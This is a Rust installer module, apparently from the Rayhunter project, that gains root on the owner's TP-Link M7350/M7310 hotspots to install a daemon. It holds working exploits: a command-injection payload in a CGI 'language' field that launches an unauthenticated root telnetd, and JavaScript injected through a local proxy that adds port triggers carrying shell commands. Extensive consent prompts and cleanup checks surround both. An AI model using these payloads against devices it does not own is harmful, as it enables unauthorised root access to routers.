use std::io::IsTerminal;
use std::net::SocketAddr;
use std::str::FromStr;
use std::time::Duration;

use anyhow::{Context, Error};
use axum::{
    Router,
    body::{Body, to_bytes},
    extract::{Request, State},
    http::uri::Uri,
    response::{IntoResponse, Response},
    routing::any,
};
use bytes::{Bytes, BytesMut};
use hyper::StatusCode;
use hyper_util::{client::legacy::connect::HttpConnector, rt::TokioExecutor};
use serde::Deserialize;
use tokio::time::sleep;

use crate::InstallTpLink;
use crate::connection::{TelnetConnection, install_config, setup_data_directory};
use crate::output::println;
use crate::util::telnet_send_command_with_output;
use crate::util::{interactive_shell, telnet_send_command, telnet_send_file};

type HttpProxyClient = hyper_util::client::legacy::Client<HttpConnector, Body>;

pub async fn main_tplink(
    InstallTpLink {
        skip_sdcard,
        admin_ip,
        sdcard_path,
        reset_config,
        data_dir,
    }: InstallTpLink,
) -> Result<(), Error> {
    #[cfg(feature = "tplink-only")]
    if !std::io::stdin().is_terminal() {
        anyhow::bail!(
            "Run the TP-Link installer interactively in a terminal; cleanup confirmation is required."
        );
    }
    if skip_sdcard
        && (!sdcard_path.is_empty() || data_dir.as_deref().is_some_and(|d| d != INTERNAL_DATA_DIR))
    {
        anyhow::bail!(
            "--skip-sdcard uses /cache/rayhunter-data only; do not combine it with SD mount or custom data paths."
        );
    }
    println!(
        "Install only on your own isolated TP-Link. The stock installer uses temporary unauthenticated root access. On v4+ a legacy port trigger can persist; remove rayhunter-root before reconnecting other clients."
    );
    let result = async {
        let is_v3 = start_telnet(&admin_ip).await?;
        tplink_run_install(
            skip_sdcard,
            admin_ip,
            sdcard_path,
            is_v3,
            reset_config,
            data_dir,
        )
        .await
    }
    .await;
    if result.is_err() {
        println!(
            "Installation incomplete: if rayhunter-root was created, remove it in the TP-Link administration UI, then reboot and verify TCP/23 is closed. Preserve rayhunter-daemon for startup."
        );
    }
    result
}

fn confirm_local_step(message: &str, expected: &str) -> Result<(), Error> {
    println!("{message}");
    if !std::io::stdin().is_terminal() {
        anyhow::bail!(
            "Interactive terminal confirmation required; no automatic security confirmation."
        );
    }
    let mut answer = String::new();
    std::io::stdin().read_line(&mut answer)?;
    if answer.trim() != expected {
        anyhow::bail!(
            "Confirmation not given. Follow the cleanup instructions before reconnecting the device."
        );
    }
    Ok(())
}

#[derive(Deserialize)]
struct V3RootResponse {
    result: u64,
}

pub async fn start_telnet(admin_ip: &str) -> Result<bool, Error> {
    let client = reqwest::Client::new();
    let addr = SocketAddr::from_str(&format!("{admin_ip}:23")).unwrap();

    println!(
        "Launching telnet on the device. If a legacy rayhunter-root trigger is present, remove it after installation/recovery, reboot and check TCP/23 is closed."
    );

    for endpoint in [
        // TP-Link M7350 v3
        // https://github.com/advisories/GHSA-ffwq-9r7p-3j6r
        // in particular: https://www.yuque.com/docs/share/fca60ef9-e5a4-462a-a984-61def4c9b132
        format!("http://{admin_ip}/cgi-bin/qcmap_web_cgi"),
        // TP-Link M7310 v1
        // (adaptation of M7350 exploit)
        format!("http://{admin_ip}/cgi-bin/web_cgi"),
    ] {
        let response = client.post(&endpoint)
            .body(r#"{"module": "webServer", "action": 1, "language": "EN';echo $(busybox telnetd -l /bin/sh);echo 1'"}"#)
            .send()
            .await?;

        if response.status() == 404 {
            continue;
        }

        let Ok(V3RootResponse { result }) = response.error_for_status()?.json().await else {
            // On TP-Link M7350 v9, the endpoint /cgi-bin/web_cgi returns 200 OK without launching telnet, and without a response body.
            continue;
        };

        if result != 0 {
            anyhow::bail!("Bad result code when trying to root device: {result}");
        }

        // resetting the language is important because otherwise the tplink's admin interface is
        // unusuable.
        let V3RootResponse { result } = client
            .post(&endpoint)
            .body(r#"{"module": "webServer", "action": 1, "language": "en"}"#)
            .send()
            .await?
            .error_for_status()?
            .json()
            .await?;

        if result != 0 {
            anyhow::bail!("Bad result code when trying to reset the language: {result}");
        }

        // Final check. On v6, all of the above steps succeed, but telnet may still not be launched.
        sleep(Duration::from_millis(1000)).await;
        if telnet_send_command(addr, "true", "exit code 0", true)
            .await
            .is_err()
        {
            continue;
        }

        println!("Detected hardware revision v3, successfully opened telnet");
        return Ok(true);
    }

    println!("This doesn't look like a v3 device, trying web-based exploit");
    tplink_launch_telnet_v5(admin_ip).await?;

    Ok(false)
}

// The v8 firmware may not provide pidof, and a stale PID file may refer to
// an unrelated process. Scan the kernel's executable links instead. A matching
// process whose executable cannot be identified is inconclusive, not stopped.
// Keep the command on one line for the telnet command protocol. Embedded
// BusyBox shells may have a 1024-byte input limit; leave room for framing.
// Short local names and a shared unavailable marker keep the scan compact.
const DAEMON_SCAN: &str = concat!(
    "rh_scan() { u=RH_SCAN_UNAVAILABLE; ",
    "test -d /proc/1 && test -r /proc/self/stat && ",
    "readlink /proc/$$/exe >/dev/null 2>&1 || { echo $u; return; }; ",
    "a=0; ",
    "for d in /proc/[0-9]*; do ",
    "test -d \"$d\" || continue; ",
    "p=${d##*/}; ",
    "e=$(readlink \"$d/exe\" 2>/dev/null) || e=; ",
    "case \"$e\" in ",
    "*/rayhunter-daemon|*/rayhunter-daemon' (deleted)') ",
    "a=1; echo RH_DAEMON_ACTIVE \"$p\"; ",
    "if [ \"$1\" = term ]; then ",
    "if [ \"$(readlink \"$d/exe\" 2>/dev/null)\" = \"$e\" ]; then ",
    "kill -TERM \"$p\" 2>/dev/null || echo RH_TERM_NOT_SENT \"$p\"; ",
    "fi; fi;; ",
    "*) ",
    "if IFS= read -r s 2>/dev/null < \"$d/stat\"; then ",
    "case \"$s\" in ",
    "*' (rayhunter-daemo) Z '*|*' (rayhunter-daemon) Z '*) ;; ",
    "*' (rayhunter-daemo) '*|*' (rayhunter-daemon) '*) ",
    "echo $u; return;; ",
    "esac; ",
    "elif test -d \"$d\"; then echo $u; return; fi;; ",
    "esac; done; ",
    "if [ \"$a\" = 0 ]; then echo RH_DAEMON_CLEAR; fi; }; "
);

fn daemon_is_clear(output: &str) -> Result<bool, Error> {
    let mut active = false;
    let mut clear = false;
    for line in output.lines().map(str::trim) {
        if line == "RH_SCAN_UNAVAILABLE" {
            anyhow::bail!("Cannot reliably inspect running processes on this firmware");
        } else if line.starts_with("RH_DAEMON_ACTIVE ") {
            active = true;
        } else if line == "RH_DAEMON_CLEAR" {
            clear = true;
        }
    }
    match (active, clear) {
        (false, true) => Ok(true),
        (true, false) => Ok(false),
        _ => anyhow::bail!("Invalid or incomplete daemon process scan"),
    }
}

async fn scan_existing_daemon(addr: SocketAddr, terminate: bool) -> Result<bool, Error> {
    let mode = if terminate { "term" } else { "check" };
    let command = format!("{DAEMON_SCAN} rh_scan {mode}");
    let output =
        telnet_send_command_with_output(addr, &command, true, Duration::from_secs(30)).await?;
    daemon_is_clear(&output)
}

async fn stop_existing_daemon(addr: SocketAddr) -> Result<(), Error> {
    println!("Checking and stopping the previous Rayhunter daemon...");
    // Signal only an executable whose path is verified, never a PID taken
    // solely from /tmp/rayhunter.pid. Do not force kill an active recorder.
    scan_existing_daemon(addr, true)
        .await
        .context("Initial daemon scan/termination did not complete")?;
    let mut clear_checks = 0;
    for attempt in 1..=10 {
        sleep(Duration::from_secs(1)).await;
        if scan_existing_daemon(addr, false)
            .await
            .with_context(|| format!("Daemon stop verification {attempt}/10 did not complete"))?
        {
            clear_checks += 1;
            if clear_checks == 2 {
                println!("Previous Rayhunter daemon is stopped.");
                return Ok(());
            }
        } else {
            clear_checks = 0;
        }
    }
    anyhow::bail!(
        "Rayhunter is still running or restarting after SIGTERM; refusing to replace its files"
    )
}

#[test]
fn daemon_scan_fits_embedded_shell_input() {
    // Keep the command body below 900 bytes, reserving generous space for
    // the command protocol's start/end markers and line terminator.
    for mode in ["term", "check"] {
        let command = format!("{DAEMON_SCAN} rh_scan {mode}");
        assert!(
            command.len() <= 900,
            "daemon scan body is {} bytes",
            command.len()
        );
    }
}

#[test]
fn daemon_scan_requires_unambiguous_evidence() {
    assert!(daemon_is_clear("RH_DAEMON_CLEAR\r\n").unwrap());
    assert!(!daemon_is_clear("RH_DAEMON_ACTIVE 123\r\n").unwrap());
    assert!(daemon_is_clear("RH_SCAN_UNAVAILABLE\nRH_DAEMON_CLEAR\n").is_err());
    assert!(daemon_is_clear("RH_DAEMON_ACTIVE 123\nRH_DAEMON_CLEAR\n").is_err());
    assert!(daemon_is_clear("command done, exit code 0\n").is_err());
    assert!(!DAEMON_SCAN.contains('\n'));
    assert!(!DAEMON_SCAN.contains("pidof"));
    assert!(!DAEMON_SCAN.contains("kill -KILL"));
}

async fn tplink_run_install(
    skip_sdcard: bool,
    admin_ip: String,
    mut sdcard_path: String,
    is_v3: bool,
    reset_config: bool,
    cli_data_dir: Option<String>,
) -> Result<(), Error> {
    println!("Connecting via telnet to {admin_ip}");
    let addr = SocketAddr::from_str(&format!("{admin_ip}:23")).unwrap();

    // An explicit no-SD installation never probes or mounts an SD card. Before
    // replacing files, check the real internal filesystem and preserve old data.
    if skip_sdcard {
        preflight_internal_storage(addr, crate::get_file!("FILE_RAYHUNTER_DAEMON").len() as u64)
            .await?;
    }
    let data_dir = if let Some(dir) = cli_data_dir {
        dir
    } else if skip_sdcard {
        INTERNAL_DATA_DIR.to_owned()
    } else {
        if sdcard_path.is_empty() {
            let try_paths = [
                // TP-Link hardware less than v9.0
                "/media/card",
                // TP-Link hardware v9.0
                "/media/sdcard",
            ];
            for path in try_paths {
                if telnet_send_command(addr, &format!("ls {path}"), "exit code 0", true)
                    .await
                    .is_ok()
                {
                    sdcard_path = path.to_owned();
                    break;
                }
            }

            if sdcard_path.is_empty() {
                // This error message is shown when the installer cannot figure out where this
                // device _would_ mount an SD card, regardless of whether the user did insert one.
                // If we get here, it's likely the installer was never tested for this hardware
                // version.
                anyhow::bail!(
                    "No SD-card mount directory was found on {try_paths:?}.\n\
                    If this M7350 has no microSD card, run the installer with the explicit --skip-sdcard option (limited internal storage).\n\
                    If an SD card is installed, confirm firmware and mount support before retrying.\n\
                    Do not continue with a persistent root Telnet service; complete the cleanup instructions above."
                );
            }
        }

        println!("Mounting sdcard on {sdcard_path}");
        if telnet_send_command(
            addr,
            &format!("mount | grep -q {sdcard_path}"),
            "exit code 0",
            true,
        )
        .await
        .is_err()
        {
            // Try to mount the SD card, and if that fails we assume the user didn't insert one.
            telnet_send_command(addr, &format!("mount /dev/mmcblk0p1 {sdcard_path}"), "exit code 0", true).await.context("Rayhunter needs a FAT-formatted SD card to function for more than a few hours. Insert one and rerun this installer, or pass --skip-sdcard")?;
        } else {
            println!("sdcard already mounted");
        }

        sdcard_path
    };

    if skip_sdcard {
        // Stop and verify the old executable without requiring BusyBox pidof
        // or trusting a possibly stale PID file.
        stop_existing_daemon(addr)
            .await
            .context("Could not stop the existing daemon; no files replaced")?;
    }
    let mut conn = TelnetConnection::new(addr, true);
    setup_data_directory(&mut conn, &data_dir).await?;
    if skip_sdcard {
        telnet_send_command(addr, "test -L /data/rayhunter && test \"$(readlink /data/rayhunter)\" = /cache/rayhunter-data && test -d /cache/rayhunter-data && test -w /cache/rayhunter-data && test ! -L /cache/rayhunter-data/qmdl", "exit code 0", true).await.context("Could not verify internal installation directory; no binary replaced")?;
    }

    install_config(&mut conn, "tplink", reset_config).await?;

    let rayhunter_daemon_bin = crate::get_file!("FILE_RAYHUNTER_DAEMON");

    telnet_send_file(
        addr,
        "/data/rayhunter/rayhunter-daemon",
        rayhunter_daemon_bin,
        true,
    )
    .await?;

    let init_script = get_rayhunter_daemon(if skip_sdcard { None } else { Some(&data_dir) });

    telnet_send_file(
        addr,
        "/etc/init.d/rayhunter_daemon",
        init_script.as_bytes(),
        true,
    )
    .await?;

    telnet_send_command(
        addr,
        "chmod ugo+x /data/rayhunter/rayhunter-daemon",
        "exit code 0",
        true,
    )
    .await?;
    telnet_send_command(
        addr,
        "chmod 755 /etc/init.d/rayhunter_daemon",
        "exit code 0",
        true,
    )
    .await?;

    // if the device is not v3, the JS-based root exploit already added rayhunter_daemon as a
    // startup script. tplink v9 does not have update-rc.d, and it was reported that *sometimes* it
    // is unreliable on other hardware revisions too.
    if is_v3 {
        telnet_send_command(
            addr,
            "update-rc.d rayhunter_daemon defaults",
            "exit code 0",
            true,
        )
        .await?;
    }

    // Also check legacy installations misidentified as v3; the firmware version
    // is inferred from a shell probe, not hardware metadata.
    if !is_v3 {
        confirm_local_step(
            &format!(
                "Files installed. Open the router's NORMAL administration UI at http://{admin_ip}, not the installer proxy. Under Settings > NAT Settings > Port Triggers, delete every rayhunter-root entry, retain rayhunter-daemon, and verify the changes were saved. Type REMOVED once done. If deletion is not possible, disconnect other clients and do not deploy."
            ),
            "REMOVED",
        )?;
    }
    if is_v3 {
        println!(
            "If your firmware has a Port Triggers settings page, check that rayhunter-root is absent even when this installer detected v3."
        );
    }
    println!(
        "Rebooting device. After reboot, verify Rayhunter starts at http://{admin_ip}:8080, TCP/23 is closed and management is restricted to trusted local access. A successful install is not a security certification."
    );

    // Reboot can close the shell before its completion marker is written.
    let _ = tokio::time::timeout(
        Duration::from_secs(15),
        telnet_send_command(addr, "reboot", "exit code 0", true),
    )
    .await;
    verify_reboot(&admin_ip).await
}

#[derive(Clone)]
struct AppState {
    client: HttpProxyClient,
    admin_ip: String,
}

async fn handler(state: State<AppState>, mut req: Request) -> Result<Response, StatusCode> {
    let path = req.uri().path();
    let path_query = req
        .uri()
        .path_and_query()
        .map(|v| v.as_str())
        .unwrap_or(path);

    let uri = format!("http://{}{}", state.admin_ip, path_query);

    // on version 5.2, this path is /settings.min.js
    // on other versions, this path is /js/settings.min.js
    let is_settings_js = path.ends_with("/settings.min.js");

    if is_settings_js {
        // It can happen that new versions of the admin JS do not take effect because of caching
        // headers. This is a problem when trying multiple versions of the installer. Delete all
        // caching headers and hope the server never erroneously returns a 304 that way.
        req.headers_mut().remove("If-Modified-Since");
        req.headers_mut().remove("If-None-Match");
    }

    *req.uri_mut() = Uri::try_from(uri).unwrap();

    let mut response = state
        .client
        .request(req)
        .await
        .map_err(|_| StatusCode::BAD_REQUEST)?
        .into_response();

    if is_settings_js {
        let (parts, body) = response.into_parts();
        let data = to_bytes(body, usize::MAX)
            .await
            .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
        let mut data = BytesMut::from(data);
        // inject some javascript into the admin UI to get us a telnet shell.
        data.extend(br#";document.addEventListener("DOMContentLoaded", () => {
        console.log("rayhunter: start polling");

        var rayhunterSleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));

        var rayhunterPoll = window.setInterval(async () => {
            Globals.models.PTModel.add({applicationName: "rayhunter-daemon", enableState: 1, entryId: 1, openPort: "2401", openProtocol: "TCP", triggerPort: "$(/etc/init.d/rayhunter_daemon start &)", triggerProtocol: "TCP"});
            console.log("rayhunter: first request succeeded, stopping rayhunter poll loop");
            window.clearInterval(rayhunterPoll);

            // Original Rayhunter installation needs the second port trigger to open the
            // installation shell. The CLI requires explicit consent before this proxy
            // runs and manual removal confirmation before reboot.
            await rayhunterSleep(1000);
            Globals.models.PTModel.add({applicationName: "rayhunter-root", enableState: 1, entryId: 2, openPort: "2402", openProtocol: "TCP", triggerPort: "$(busybox telnetd -l /bin/sh &)", triggerProtocol: "TCP"});

            // Do not use alert(), instead replace page with success message. Using alert() will
            // block the event loop in such a way that any background promises are blocked from
            // progress too. For example: The HTTP requests to register our port triggers!
            document.body.innerHTML = "<h1>Setup request sent. Return to the installer. Remove the rayhunter-root port trigger in the router administration UI before reboot.</h1>";
        }, 1000);
        });"#);
        response = Response::from_parts(parts, Body::from(Bytes::from(data)));
        response.headers_mut().remove("Content-Length");
    }

    Ok(response)
}

async fn tplink_launch_telnet_v5(admin_ip: &str) -> Result<(), Error> {
    let addr = SocketAddr::from_str(&format!("{admin_ip}:23")).unwrap();

    if tokio::time::timeout(
        Duration::from_secs(5),
        telnet_send_command(addr, "true", "exit code 0", true),
    )
    .await
    .is_ok_and(|result| result.is_ok())
    {
        println!("telnet already appears to be running");
        return Ok(());
    }

    confirm_local_step(
        "The original TP-Link v4+ installation method creates a root port trigger that can remain active across reboots. Use only on your own isolated device. You must remove rayhunter-root in the normal router administration UI and verify TCP/23 is closed after reboot. Type CONTINUE to authorize this temporary setup step.",
        "CONTINUE",
    )?;

    let client: HttpProxyClient =
        hyper_util::client::legacy::Client::<(), ()>::builder(TokioExecutor::new())
            .build(HttpConnector::new());

    let app = Router::new()
        .route("/", any(handler))
        .route("/{*path}", any(handler))
        .with_state(AppState {
            client,
            admin_ip: admin_ip.to_owned(),
        });

    let bind_addr = "127.0.0.1:4000";
    let listener = tokio::net::TcpListener::bind(bind_addr)
        .await
        .with_context(|| format!(
            "Failed to bind to {bind_addr}. Is another process using this port?\n\
             Try closing any application that might be listening on port 4000 and rerun the installer."
        ))?;

    println!("Listening on http://{}", listener.local_addr().unwrap());
    println!("Please open above URL in your browser and log into the router to continue.");

    let handle = tokio::spawn(async move { axum::serve(listener, app).await });

    let wait = tokio::time::timeout(Duration::from_secs(300), async {
        loop {
            if tokio::time::timeout(
                Duration::from_secs(5),
                telnet_send_command(addr, "true", "exit code 0", true),
            )
            .await
            .is_ok_and(|result| result.is_ok())
            {
                break;
            }
            sleep(Duration::from_millis(1000)).await;
        }
    })
    .await;
    if wait.is_err() {
        handle.abort();
        anyhow::bail!(
            "Timed out waiting for installation shell. Remove rayhunter-root if present, then reboot before reconnecting other clients."
        );
    }

    // give the JavaScript code some additional time to run and persist the port triggers.
    sleep(Duration::from_millis(1000)).await;

    handle.abort();

    Ok(())
}

const INTERNAL_DATA_DIR: &str = "/cache/rayhunter-data";
const INTERNAL_RESERVE_KIB: u64 = 32 * 1024;

/// BusyBox df -Pk: parse the available 1-KiB blocks only for the requested
/// filesystem. Reject missing, wrapped or ambiguous output rather than guess.
fn available_kib(output: &str) -> Option<u64> {
    let mut values = output.lines().filter_map(|line| {
        let f: Vec<_> = line.split_whitespace().collect();
        if f.len() != 6
            || !f[4].ends_with('%')
            || !f[5].starts_with('/')
            || matches!(f[0], "tmpfs" | "ramfs" | "devtmpfs" | "rootfs")
        {
            return None;
        }
        f[3].parse::<u64>().ok()
    });
    let first = values.next()?;
    if values.next().is_some() {
        None
    } else {
        Some(first)
    }
}
fn enough_internal_space(available: u64, payload: u64, migration_kib: u64) -> bool {
    available
        >= payload
            .div_ceil(1024)
            .saturating_add(migration_kib)
            .saturating_add(INTERNAL_RESERVE_KIB)
}
async fn preflight_internal_storage(addr: SocketAddr, payload: u64) -> Result<(), Error> {
    // Reject an existing symlink to another location instead of unlinking it.
    // A real old installation directory can be migrated by the shared installer.
    telnet_send_command(addr,
        "test -d /cache && test -w /cache && test ! -L /cache/rayhunter-data && { test ! -L /data/rayhunter || { test \"$(readlink /data/rayhunter)\" = /cache/rayhunter-data && test -d /cache/rayhunter-data; }; } && { test ! -d /cache/rayhunter-data || test -L /data/rayhunter || test ! -e /data/rayhunter; }",
        "exit code 0", true).await.context("Internal storage or existing installation layout is not safe to migrate. Back up existing recordings/config and resolve the layout before retrying.")?;
    let df = telnet_send_command_with_output(addr, "df -Pk /cache", true, Duration::from_secs(10))
        .await?;
    let free =
        available_kib(&df).context("Cannot verify free space on /cache; no files replaced")?;
    let du = telnet_send_command_with_output(addr,
        "if [ -d /data/rayhunter ] && [ ! -L /data/rayhunter ]; then du -sk /data/rayhunter; else echo 0; fi",
        true, Duration::from_secs(15)).await?;
    let migration = du
        .lines()
        .find_map(|l| l.split_whitespace().next()?.parse::<u64>().ok())
        .context("Cannot verify existing installation size; no files replaced")?;
    if !enough_internal_space(free, payload, migration) {
        anyhow::bail!(
            "Internal storage has {} MiB free; need space for a verified transfer, existing data migration and a 32 MiB reserve. Back up and free space before retrying.",
            free / 1024
        );
    }
    println!(
        "Internal storage preflight passed ({} MiB free). No SD mount will be attempted.",
        free / 1024
    );
    Ok(())
}

async fn verify_reboot(admin_ip: &str) -> Result<(), Error> {
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(2))
        .build()?;
    let addr: SocketAddr = format!("{admin_ip}:23").parse()?;
    // Allow the old daemon to stop. Require the local UI to return and two
    // consecutive explicit connection refusals; a timeout is NOT proof.
    sleep(Duration::from_secs(10)).await;
    let mut refused = 0;
    for _ in 0..30 {
        let ready = client
            .get(format!("http://{admin_ip}:8080/api/cell-info"))
            .send()
            .await
            .is_ok_and(|r| r.status().is_success() || r.status() == StatusCode::UNAUTHORIZED);
        if ready {
            match tokio::time::timeout(Duration::from_secs(2), tokio::net::TcpStream::connect(addr))
                .await
            {
                Ok(Ok(_)) => anyhow::bail!(
                    "Rayhunter UI reachable but TCP/23 is OPEN. Remove the legacy root trigger and reboot before use."
                ),
                Ok(Err(e)) if e.kind() == std::io::ErrorKind::ConnectionRefused => {
                    refused += 1;
                    if refused >= 2 {
                        println!(
                            "Rayhunter UI reachable and TCP/23 refused twice. Verify local management isolation."
                        );
                        return Ok(());
                    }
                }
                _ => refused = 0,
            }
        } else {
            refused = 0;
        }
        sleep(Duration::from_secs(3)).await;
    }
    anyhow::bail!(
        "Post-reboot UI / closed TCP/23 verification inconclusive. Reconnect to the hotspot and check both manually; do not treat installation as verified."
    )
}

fn get_rayhunter_daemon(sdcard_path: Option<&str>) -> String {
    // Even though TP-Link eventually auto-mounts the SD card, it sometimes does so too late. And
    // changing the order in which daemons are started up seems to not work reliably.
    //
    // This part of the daemon dynamically generated because we may have to eventually add logic
    // specific to a particular hardware revision here.
    let prestart = match sdcard_path {
        Some(path) => {
            format!("(mount /dev/mmcblk0p1 {path} || true) 2>&1 | tee /tmp/rayhunter-mount.log")
        }
        None => "export RAYHUNTER_INTERNAL_STORAGE=1".to_owned(),
    };
    let script = crate::RAYHUNTER_DAEMON_INIT.replace("#RAYHUNTER-PRESTART", &prestart);
    if sdcard_path.is_none() {
        script.replace("RUST_LOG=info", "RUST_LOG=warn")
    } else {
        script
    }
}

/// Root the TP-Link device and open an interactive shell
pub async fn shell(admin_ip: &str) -> Result<(), Error> {
    start_telnet(admin_ip).await?;
    interactive_shell(admin_ip, 23, true).await
}

#[test]
fn test_get_rayhunter_daemon() {
    let s = get_rayhunter_daemon(Some("/media/card"));
    assert!(s.contains("mount /dev/mmcblk0p1 /media/card"));

    let s = get_rayhunter_daemon(None);
    assert!(!s.contains("mmcblk0p1"));
    assert!(!s.contains("#RAYHUNTER-PRESTART"));
}

#[test]
fn internal_storage_preflight_bounds_and_init() {
    assert_eq!(
        available_kib(
            "Filesystem 1024-blocks Used Available Capacity Mounted on\n/dev/cache 120000 20000 100000 17% /cache\n"
        ),
        Some(100000)
    );
    assert_eq!(available_kib("garbage"), None);
    assert!(!enough_internal_space(32768, 1, 0));
    assert!(enough_internal_space(50000, 8 * 1024 * 1024, 1000));
    assert!(!enough_internal_space(50000, 8 * 1024 * 1024, 15000));
    assert!(get_rayhunter_daemon(None).contains("RAYHUNTER_INTERNAL_STORAGE=1"));
}
